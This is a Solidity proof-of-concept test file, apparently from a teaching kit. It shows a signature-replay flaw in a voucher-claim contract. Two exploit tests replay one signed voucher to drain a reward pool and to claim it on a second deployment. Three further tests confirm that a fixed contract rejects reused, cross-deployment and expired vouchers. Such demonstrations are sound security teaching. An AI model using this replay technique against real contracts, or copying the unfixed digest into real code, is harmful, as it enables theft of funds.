// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {PoCBase} from "poc-kit/PoCBase.sol";
import {MockERC20} from "poc-kit/utils/MockERC20.sol";
import {VoucherClaim} from "poc-kit/examples/signature-replay/VoucherClaim.sol";
import {VoucherClaimFixed} from "poc-kit/examples/signature-replay/VoucherClaimFixed.sol";

contract SignatureReplayTest is PoCBase {
    MockERC20 internal token;
    address internal signer;
    uint256 internal signerKey;

    uint256 internal constant POOL = 1_000e18;
    uint256 internal constant VOUCHER = 100e18;

    function setUp() public {
        token = new MockERC20("Reward", "RWD", 18);
        (signer, signerKey) = makeAddrAndKey("signer");
    }

    /// @notice One voucher for 100 RWD is replayed until the pool is empty.
    function test_exploit_replaySameVoucher() public {
        VoucherClaim claims = new VoucherClaim(token, signer);
        token.mint(address(claims), POOL);
        snapshot(address(token), attacker);

        bytes32 digest = keccak256(abi.encodePacked(attacker, VOUCHER));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(signerKey, digest);

        vm.startPrank(attacker);
        for (uint256 i; i < POOL / VOUCHER; ++i) {
            claims.claim(attacker, VOUCHER, v, r, s);
        }
        vm.stopPrank();

        logDelta("attacker", address(token), attacker);
        assertGainAtLeast(address(token), attacker, POOL);
        assertEq(token.balanceOf(address(claims)), 0, "pool should be drained");
    }

    /// @notice The same voucher is also valid on a second deployment (another chain or
    ///         a redeploy), because the digest does not include the contract address.
    function test_exploit_replayAcrossDeployments() public {
        VoucherClaim first = new VoucherClaim(token, signer);
        VoucherClaim second = new VoucherClaim(token, signer);
        token.mint(address(first), VOUCHER);
        token.mint(address(second), VOUCHER);

        (uint8 v, bytes32 r, bytes32 s) = vm.sign(signerKey, keccak256(abi.encodePacked(attacker, VOUCHER)));

        vm.startPrank(attacker);
        first.claim(attacker, VOUCHER, v, r, s);
        second.claim(attacker, VOUCHER, v, r, s);
        vm.stopPrank();

        assertEq(token.balanceOf(attacker), 2 * VOUCHER);
    }

    /// @notice The fixed contract accepts a voucher exactly once.
    function test_fix_voucherUsableOnce() public {
        VoucherClaimFixed claims = new VoucherClaimFixed(token, signer);
        token.mint(address(claims), POOL);

        uint256 deadline = block.timestamp + 1 hours;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(signerKey, claims.digest(attacker, VOUCHER, 0, deadline));

        vm.startPrank(attacker);
        claims.claim(attacker, VOUCHER, deadline, v, r, s);
        vm.expectRevert(VoucherClaimFixed.BadSignature.selector);
        claims.claim(attacker, VOUCHER, deadline, v, r, s);
        vm.stopPrank();

        assertEq(token.balanceOf(attacker), VOUCHER);
    }

    /// @notice A voucher signed for one deployment is rejected by another.
    function test_fix_voucherBoundToDeployment() public {
        VoucherClaimFixed first = new VoucherClaimFixed(token, signer);
        VoucherClaimFixed second = new VoucherClaimFixed(token, signer);
        token.mint(address(second), VOUCHER);

        uint256 deadline = block.timestamp + 1 hours;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(signerKey, first.digest(attacker, VOUCHER, 0, deadline));

        vm.prank(attacker);
        vm.expectRevert(VoucherClaimFixed.BadSignature.selector);
        second.claim(attacker, VOUCHER, deadline, v, r, s);
    }

    /// @notice Expired vouchers are rejected.
    function test_fix_expiredVoucherRejected() public {
        VoucherClaimFixed claims = new VoucherClaimFixed(token, signer);
        token.mint(address(claims), VOUCHER);

        uint256 deadline = block.timestamp + 1 hours;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(signerKey, claims.digest(attacker, VOUCHER, 0, deadline));

        vm.warp(deadline + 1);
        vm.prank(attacker);
        vm.expectRevert(VoucherClaimFixed.Expired.selector);
        claims.claim(attacker, VOUCHER, deadline, v, r, s);
    }
}
